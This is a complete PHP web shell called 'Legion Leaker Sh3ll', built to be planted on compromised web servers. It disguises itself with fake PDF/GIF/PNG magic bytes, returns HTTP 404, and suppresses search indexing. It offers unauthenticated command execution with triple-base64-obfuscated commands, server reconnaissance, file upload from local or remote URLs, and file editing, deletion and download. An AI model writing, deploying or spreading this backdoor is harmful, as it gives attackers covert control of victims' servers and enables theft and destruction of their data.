<?php
ob_start();
session_start();
error_reporting(0);
ini_set("display_errors", 0);
?>%PDF- %GIF98; %PNG;<!doctypehtml><html><head><title>Legion Leaker Sh3ll</title><meta content="special_one"name="author"><meta content="width=device-width,initial-scale=1"name="viewport"><meta content="Crushed Is Batter Than Fixing"name="description"><meta content="Crushed Is Batter Than Fixing"property="og:description"><meta content="noindex"name="robots"><meta content="noindex"name="googlebot"><meta content="#000000"name="theme-color"></head><body bgcolor="#1f1f1f"text="#ffffff"><link href=""rel="stylesheet"type="text/css"><link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/5.13.0/css/all.min.css"rel="stylesheet"><style>@import url(https://fonts.googleapis.com/css?family=Dosis);@import url(https://fonts.googleapis.com/css?family=Bungee);body{font-family:Dosis,cursive;text-shadow:0 0 1px #757575;background-color:#080944}body::-webkit-scrollbar{width:12px}body::-webkit-scrollbar-track{background:#1f1f1f}body::-webkit-scrollbar-thumb{background-color:#1f1f1f;border:3px solid gray}#content tr:hover{background-color:#636263;text-shadow:0 0 10px #fff}#content .first{background-color:#25383c}#content .first:hover{background-color:#25383c;text-shadow:0 0 1px #757575}table{border:1px #000 dotted;table-layout:fixed;word-break:break-all}textarea{max-width:95%;max-height:100%;resize:none;outline:0;overflow:auto;background:0 0;color:#fff}textarea::-webkit-scrollbar{width:12px}textarea::-webkit-scrollbar-track{background:#1f1f1f}textarea::-webkit-scrollbar-thumb{background-color:#1f1f1f;border:3px solid gray}a{color:#fff;text-decoration:none}a:hover{color:gold;text-shadow:0 0 10px #fff}input,select,textarea{border:1px #000 solid;-moz-border-radius:5px;-webkit-border-radius:5px;border-radius:5px}.gas{background-color:#1f1f1f;color:#fff;cursor:pointer}select{background-color:transparent;color:#fff}select:after{cursor:pointer}.linka{background-color:transparent;color:#fff}.up{background-color:transparent;color:#fff}option{background-color:#1f1f1f}::-webkit-file-upload-button{background:0 0;color:#fff;border-color:#fff;cursor:pointer}</style><script>function setfilename(val) {
    filename = val.split('\\').pop().split('/').pop();
    document.getElementById('file_name').value = filename;
}

async function loadFile(file) {
    let text = await file.text();
    document.getElementById("raw_upload_data").innerHTML = text;
}</script><center><font face="Bungee"size="5"style="text-shadow:4px 4px 2px rgba(0,255,0,.6)">Legion Leaker Sh3ll</font></center><table align="center"border="0"cellpadding="3"cellspacing="1"width="100%"><tr><td>
<?php
if (function_exists("set_time_limit")) {
    @set_time_limit(0);
}

@http_response_code(404);
$disfunc = @ini_get("disable_functions");

if (empty($disfunc)) {
    $disf = "<font color='gold'>NONE</font>";
} else {
    $disf = "<font color='red'>" . $disfunc . "</font>";
}

function author() {
    echo "<center><br>Legion Leaker Team -" . date("Y") . "</center>";
    die;
}

function check_dir() {
    if (isset($_GET["path"])) {
        $current_path = $_GET["path"];
    } else {
        $current_path = getcwd();
    }
    if (is_writable($current_path)) {
        return "<font color='green'>Writeable</font>";
    } else {
        return "<font color='red'>Writeable</font>";
    }
}

function check_root() {
    if (is_writable($_SERVER["DOCUMENT_ROOT"])) {
        return "<font color='green'>Writeable</font>";
    } else {
        return "<font color='red'>Writeable</font>";
    }
}

function xrmdir($dir) {
    $items = scandir($dir);
    foreach ($items as $item) {
        if ($item === "." || $item === "..") {
            continue;
        }
        $path = $dir . "/" . $item;
        if (is_dir($path)) {
            xrmdir($path);
        } else {
            unlink($path);
        }
    }
    rmdir($dir);
}

function download($file) {
    if (!is_readable($file)) {
        red("Cannot Download File / Unreadable File !");
        die;
    }
    header("Content-Description: File Transfer");
    header("Content-Type: application/octet-stream");
    header("Content-Disposition: attachment; filename=\"" . basename($file) . "\"");
    header("Expires: 0");
    header("Cache-Control: must-revalidate");
    header("Pragma: public");
    header("Content-Length: " . filesize($file));
    flush();
    readfile($file);
    die;
}

function owner($file) {
    if (function_exists("posix_getpwuid")) {
        $tod = @posix_getpwuid(fileowner($file));
        return "<center>" . $tod["name"] . "</center>";
    } else {
        return "<center>" . fileowner($file) . "</center>";
    }
}

function check_writable($current_path) {
    $permission = substr(sprintf("%o", @fileperms($current_path)), -4);
    if (is_writable($current_path)) {
        return "<font color='green'>" . $permission . "</font>";
    } else {
        return "<font color='red'>" . $permission . "</font>";
    }
}

function execute_command($command, $current_path) {
    if (!function_exists("proc_open")) {
        die("proc_open function disabled !");
    } elseif (!function_exists("base64_decode")) {
        die("base64_decode function disabled !");
    }
    $decoded_cmd = base64_decode(base64_decode(base64_decode($command)));
    $process = @proc_open(
        $decoded_cmd,
        array(0 => array("pipe", "r"), 1 => array("pipe", "w"), 2 => array("pipe", "r")),
        $pipes,
        $current_path
    );
    echo "<textarea rows='25' cols='100'>" . htmlspecialchars(stream_get_contents($pipes[1])) . "</textarea><br><br>";
}

function ipserv() {
    if (empty($_SERVER["SERVER_ADDR"])) {
        $resolved_ip = gethostbyname($_SERVER["SERVER_NAME"]);
        if (empty($resolved_ip)) {
            return $_SERVER["SERVER_NAME"];
        }
        return $resolved_ip;
    } else {
        return $_SERVER["SERVER_ADDR"];
    }
}

function file_icon($file) {
    return "<i class=\"fa fa-file\" style=\"color: #d6d4ce\"></i> ";
}

function filedate($file) {
    return date("F d Y g:i:s", filemtime($file));
}

function unzip($file, $current_path) {
    if (!is_readable($file)) {
        red("Cannot Unzip File / Unreadable File !");
        die;
    } elseif (strpos(file_get_contents($file), "PK\x03\x04") === false) {
        red("This isn't Zip File !");
        die;
    }
    $zip = new ZipArchive();
    $res = $zip->open($file);
    if ($res == true) {
        $zip->extractTo($current_path);
        $zip->close();
        green("Success Unzip File !");
    } else {
        red("Failed to Unzip File !");
    }
}

function green($text) {
    echo "<center><font color='green'>" . $text . "</center></font>";
}

function red($text) {
    echo "<center><font color='red'>" . $text . "</center></font>";
}

echo "Server IP : <font color='gold'>" . ipserv() . "</font> &nbsp;/&nbsp; Your IP : <font color='gold'>" . $_SERVER["REMOTE_ADDR"] . "</font><br>";
echo "Web Server : <font color='gold'>" . $_SERVER["SERVER_SOFTWARE"] . "</font><br>";
echo "System : <font color='gold'>" . php_uname() . "</font><br>";
echo "User : <font color='gold'>" . @get_current_user() . "&nbsp;</font>( <font color='gold'>" . @getmyuid() . "</font>)<br>";
echo "PHP Version : <font color='gold'>" . @phpversion() . "</font><br>";
echo "Disable Function : " . $disf . "</font><br>";
echo "MySQL : ";
if (function_exists("mysql_connect")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; Perl : ";
if (file_exists("/usr/bin/perl")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; Python : ";
if (file_exists("/usr/bin/python2")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; cURL : ";
if (function_exists("curl_init")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}
echo " &nbsp;|&nbsp; WGET : ";
if (file_exists("/usr/bin/wget")) {
    echo "<font color=green>ON</font>";
} else {
    echo "<font color=red>OFF</font>";
}

foreach ($_POST as $key => $value) {
    $_POST[$key] = stripslashes($value);
}

if (isset($_GET["path"])) {
    $current_path = $_GET["path"];
    $path_parts = $_GET["path"];
} else {
    $current_path = getcwd();
    $path_parts = getcwd();
}

$current_path = str_replace("\\", "/", $current_path);
$path_segments = explode("/", $current_path);
$dir_entries = @scandir($current_path);

echo "<br>Directory (" . check_writable($current_path) . ") : &nbsp;";
foreach ($path_segments as $id => $segment) {
    if ($segment == '' && $id == 0) {
        $is_root = true;
        echo "<a href=\"?path=/\">/</a>";
        continue;
    }
    if ($segment == '') {
        continue;
    }
    echo "<a href=\"?path=";
    for ($i = 0; $i <= $id; $i++) {
        echo "{$path_segments[$i]}";
        if ($i != $id) {
            echo "/";
        }
    }
    echo "\">" . $segment . "</a>/";
}

echo "</td></tr><tr><td>";

if (isset($_POST["upload_submit"])) {
    if ($_POST["target_dir"] == "2") {
        $current_path = $_SERVER["DOCUMENT_ROOT"];
    }
    if (isset($_POST["file_upload"])) {
        $data = @file_put_contents(
            $current_path . "/" . $_FILES["file"]["name"],
            @file_get_contents($_FILES["file"]["tmp_name"])
        );
        if (file_exists($current_path . "/" . $_FILES["file"]["name"])) {
            echo "File Uploaded ! &nbsp;<font color='gold'><i>" . $current_path . "/" . $_FILES["file"]["name"] . "</i></font><br><br>";
        } else {
            echo "<font color='red'>Failed to Upload !<br><br>";
        }
    } elseif (isset($_POST["link_upload"])) {
        if (empty($_POST["link_filename"])) {
            die("Filename cannot be empty !");
        }
        if ($_POST["target_dir"] == "2") {
            $current_path = $_SERVER["DOCUMENT_ROOT"];
        }
        $data = @file_put_contents(
            $current_path . "/" . $_POST["link_filename"],
            @file_get_contents($_POST["source_url"])
        );
        if (file_exists($current_path . "/" . $_POST["link_filename"])) {
            echo "File Uploaded ! &nbsp;<font color='gold'><i>" . $current_path . "/" . $_POST["link_filename"] . "</i></font><br><br>";
        } else {
            echo "<font color='red'>Failed to Upload !<br><br>";
        }
    } elseif (isset($_POST["raw_upload"])) {
        $raw_upload_data = $_POST["raw_upload_data"];
        $raw_upload_name = $_POST["raw_upload_name"];
        if ($raw_upload_data) {
            echo "string";
        }
        @file_put_contents($current_path . "/" . $raw_upload_name, $raw_upload_data);
        if (file_exists($current_path . "/" . $raw_upload_name)) {
            echo "File Uploaded ! &nbsp;<font color='gold'><i>" . $current_path . "/" . $raw_upload_name . "</i></font><br><br>";
        } else {
            echo "<font color='red'>Failed to Upload !<br><br>";
        }
    }
}

echo "</table><br>";
echo "<table width=\"100%\" border=\"0\" cellpadding=\"3\" cellspacing=\"1\" align=\"center\">";
echo "<th>[ &nbsp;<a href=\"" . $_SERVER["SCRIPT_NAME"] . "\">Home</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $current_path . "&command=execute\">Command</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $current_path . "&upload=execute\">Upload File</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $current_path . "&lock=execute\">Lock Shell</a>&nbsp; ]</th>";
echo "<th>[ &nbsp;<a href=\"?path=" . $current_path . "&logout=execute\">Logout</a>&nbsp; ]</th>";
echo "</table><br>";

if (isset($_GET["fileloc"])) {
    echo "<tr><td>Current File : " . $_GET["fileloc"];
    echo "</tr></td></table><br/>";
    echo "<pre>" . htmlspecialchars(file_get_contents($_GET["fileloc"])) . "</pre>";
    author();
} elseif (isset($_GET["view"]) && $_POST["selected_option"] == "delete") {
    if (is_dir($_POST["path"])) {
        xrmdir($_POST["path"]);
        if (file_exists($_POST["path"])) {
            red("Failed to delete Directory !");
        } else {
            green("Delete Directory Success !");
        }
    } elseif (is_file($_POST["path"])) {
        @unlink($_POST["path"]);
        if (file_exists($_POST["path"])) {
            red("Failed to Delete File !");
        } else {
            green("Delete File <i>" . basename($_POST["path"]) . "</i> Success !");
        }
    }
} elseif (isset($_GET["view"]) && $_POST["selected_option"] == "rename") {
    $current_target = isset($_POST["path"]) ? $_POST["path"] : "";
    $initial_name = !empty($_POST["name"]) ? $_POST["name"] : (isset($_POST["newname"]) ? $_POST["newname"] : basename($current_target));

    if (isset($_POST["rename_submit"])) {
        $new_target = isset($_POST["newname"]) ? $_POST["newname"] : "";
        if ($new_target !== "" && strpos($new_target, "/") === false && strpos($new_target, "\\") === false && $current_target !== "") {
            $new_target = dirname($current_target) . "/" . $new_target;
        }
        $ren = ($current_target !== "" && $new_target !== "") ? @rename($current_target, $new_target) : false;
        if ($ren == true) {
            green("Change Name Success !");
            $initial_name = basename($new_target);
            $current_target = $new_target;
        } else {
            red("Change Name Failed !");
        }
    }
    echo "<center>" . htmlspecialchars($current_target) . "<br>";
    echo "<form method=\"post\">\n    New Name : <input name=\"newname\" type=\"text\" class=\"up\" size=\"20\" value=\"" . htmlspecialchars($initial_name) . "\" />\n    <input type=\"hidden\" name=\"name\" value=\"" . htmlspecialchars($initial_name) . "\">\n    <input type=\"hidden\" name=\"path\" value=\"" . htmlspecialchars($current_target) . "\">\n    <input type=\"hidden\" name=\"selected_option\" value=\"rename\">\n    <input type=\"submit\" value=\"Change\" name=\"rename_submit\" class=\"up\" style=\"cursor: pointer; border-color: #fff\"/>\n    </form>";
} elseif (isset($_GET["view"]) && $_POST["selected_option"] == "edit") {
    if (isset($_POST["update_file"])) {
        $edit = @file_put_contents($_POST["path"], $_POST["src"]);
        if ($edit == true) {
            green("Edit File Success !");
        } else {
            red("Edit File Failed !");
        }
    }
    echo "<center>" . $_POST["path"] . "<br><br>";
    echo "<form method=\"post\">\n<textarea cols=80 rows=20 name=\"src\">" . htmlspecialchars(file_get_contents($_POST["path"])) . "</textarea><br>\n    <input type=\"hidden\" name=\"path\" value=\"" . $_POST["path"] . "\">\n    <input type=\"hidden\" name=\"selected_option\" value=\"edit\">\n    <input type=\"submit\" value=\"Edit File\" name=\"update_file\" />\n    </form><br>";
} elseif (isset($_GET["view"]) && $_POST["selected_option"] == "download") {
    download($_POST["path"]);
} elseif (isset($_GET["view"]) && $_POST["selected_option"] == "unzip") {
    unzip($_POST["path"], $current_path);
} elseif ($_REQUEST["upload"] == "execute") {
    echo "<center>Upload File : ";
    echo "<form enctype=\"multipart/form-data\" method=\"post\">\n<input type=\"radio\" value=\"1\" name=\"target_dir\" checked>current_dir [ " . check_dir() . " ]\n<input type=\"radio\" value=\"2\" name=\"target_dir\" >document_root [ " . check_root() . " ]\n<br>\n<input type=\"hidden\" name=\"upload_submit\" value=\"aplod\">\n<input type=\"file\" name=\"file\"><input type=\"submit\" name=\"file_upload\" value=\"Upload\" class=\"up\" style=\"cursor: pointer; border-color: #fff\"><br><br>\nUpload File From Link :<br>\n<input type=\"text\" name=\"source_url\" class=\"up\" placeholder=\"https://anon7.xyz/upload.txt\">&nbsp;<input type=\"text\" name=\"link_filename\" class=\"up\" size=\"3\" placeholder=\"file.txt\"><input type=\"submit\" name=\"link_upload\" value=\"Upload\" class=\"up\" style=\"cursor: pointer; border-color: #fff\">\n<br><br>403 Upload File<br>\n<input type=\"file\" id=\"datanya\" onchange=\"setfilename(this.value); loadFile(this.files[0])\"/>\n<input type=\"hidden\" name=\"raw_upload_name\" id=\"file_name\">\n<textarea style=\"display: none\" id=\"raw_upload_data\" name=\"raw_upload_data\"></textarea>\n<input type=\"submit\" name=\"raw_upload\" value=\"Upload\" class=\"up\" style=\"cursor: pointer; border-color: #fff\">\n</form><br><br></center>";
} elseif ($_GET["command"] == "execute") {
    echo "<center>";
    echo "<form method=\"post\" onsubmit=\"document.getElementById('commandnya').value = btoa(btoa(btoa(document.getElementById('commandnya').value)))\">\n    " . @get_current_user() . "@" . ipserv() . ":~ $ <input type=\"text\" name=\"command\" id=\"commandnya\" style=\"background-color: #1f1f1f; color: #fff\">\n    <input type=\"submit\" name=\"execute_command_submit\" value=\" >> \" class=\"up\" style=\"cursor: pointer; border-color: #fff\">\n</form><br>";
    if (isset($_POST["execute_command_submit"])) {
        execute_command($_POST["command"], $current_path);
    }
    echo "</center>";
} elseif ($_GET["lock"] == "execute") {
    $lock_handle = fopen("ad1lla.txt", "w");
    fwrite($lock_handle, "https://t.me/unpatcheds");
    echo "<center><h1>Lock shell</h1></center><div class=content><center><br>";
    echo "<b style='background:green;'>shell LOCKED SUCCESSFULLY</b><br>";
} elseif ($_GET["logout"] == "execute") {
    session_destroy();
}

if (!is_readable($current_path)) {
    die("<center>This directory is unreadable :(</center>");
}

echo "<div id=\"content\"><table width=\"100%\" border=\"0\" cellpadding=\"3\" cellspacing=\"1\" align=\"center\">\n<tr class=\"first\">\n<td><center>Name</center></td>\n<td><center>Size</center></td>\n<td><center>Last Modified</center></td>\n<td><center>Owner</center></td>\n<td><center>Permissions</center></td>\n<td><center>Options</center></td>\n</tr>";

foreach ($dir_entries as $dir) {
    if (!is_dir($current_path . "/" . $dir) || $dir == ".") {
        continue;
    }
    echo "<tr>\n    <td><i class='fa fa-folder' style='color: #ffe19a'></i> <a href=\"?path=" . $current_path . "/" . $dir . "\">" . $dir . "</a></td>\n    <td><center>--</center></td>\n    <td><center>" . filedate($current_path . "/" . $dir) . "</center></td>\n    <td>" . owner($current_path . "/" . $dir) . "</td>\n    <td><center>";
    if (is_writable($current_path . "/" . $dir)) {
        echo "<font color=\"green\">";
    } elseif (!is_readable($current_path . "/" . $dir)) {
        echo "<font color=\"red\">";
    }
    echo get_permission($current_path . "/" . $dir);
    if (is_writable($current_path . "/" . $dir) || !is_readable($current_path . "/" . $dir)) {
        echo "</font>";
    }
    echo "</center></td><td><center><form method=\"POST\" action=\"?view&path={$current_path}\">\n    <select name=\"selected_option\">\n    <option value=\"\"></option>\n    <option value=\"delete\">Delete</option>\n    <option value=\"rename\">Rename</option>\n    </select>\n    <input type=\"hidden\" name=\"type\" value=\"dir\">\n    <input type=\"hidden\" name=\"name\" value=\"{$dir}\">\n    <input type=\"hidden\" name=\"path\" value=\"{$current_path}/{$dir}\">\n    <input type=\"submit\" class=\"gas\" value=\">\" />\n    </form></center></td>\n    </tr>";
}

echo "<tr class=\"first\"><td></td><td></td><td></td><td></td><td></td><td></td></tr>";

foreach ($dir_entries as $file) {
    if (!is_file("{$current_path}/{$file}")) {
        continue;
    }
    $size = filesize("{$current_path}/{$file}") / 1024;
    $size = round($size, 3);
    if ($size >= 1024) {
        $size = round($size / 1024, 2) . " MB";
    } else {
        $size = $size . " KB";
    }
    echo "<tr>\n<td>" . file_icon($current_path . "/" . $file) . "<a href=\"?fileloc={$current_path}/{$file}&path={$current_path}\">{$file}</a></td>\n<td><center>" . $size . "</center></td>\n<td><center>" . filedate($current_path . "/" . $file) . "</center></td>\n<td>" . owner($current_path . "/" . $file) . "</td>\n<td><center>";
    if (is_writable("{$current_path}/{$file}")) {
        echo "<font color=\"green\">";
    } elseif (!is_readable("{$current_path}/{$file}")) {
        echo "<font color=\"red\">";
    }
    echo get_permission("{$current_path}/{$file}");
    if (is_writable("{$current_path}/{$file}") || !is_readable("{$current_path}/{$file}")) {
        echo "</font>";
    }
    echo "</center></td><td><center>\n<form method=\"post\" action=\"?view&path={$current_path}\">\n<select name=\"selected_option\">\n<option value=\"\"></option>\n<option value=\"delete\">Delete</option>\n<option value=\"download\">Download</option>\n<option value=\"rename\">Rename</option>\n<option value=\"edit\">Edit</option>";
    if (class_exists("ZipArchive")) {
        echo "<option value=\"unzip\">Unzip</option>";
    }
    echo "</select>\n<input type=\"hidden\" name=\"type\" value=\"file\">\n<input type=\"hidden\" name=\"name\" value=\"{$file}\">\n<input type=\"hidden\" name=\"path\" value=\"{$current_path}/{$file}\">\n<input type=\"submit\" class=\"gas\" value=\">\" />\n</form></center></td>\n</tr>";
}

echo "</tr></td></table></table>";
author();

function get_permission($file) {
    $permission = substr(sprintf("%o", @fileperms($file)), -4);
    return $permission;
}
?>
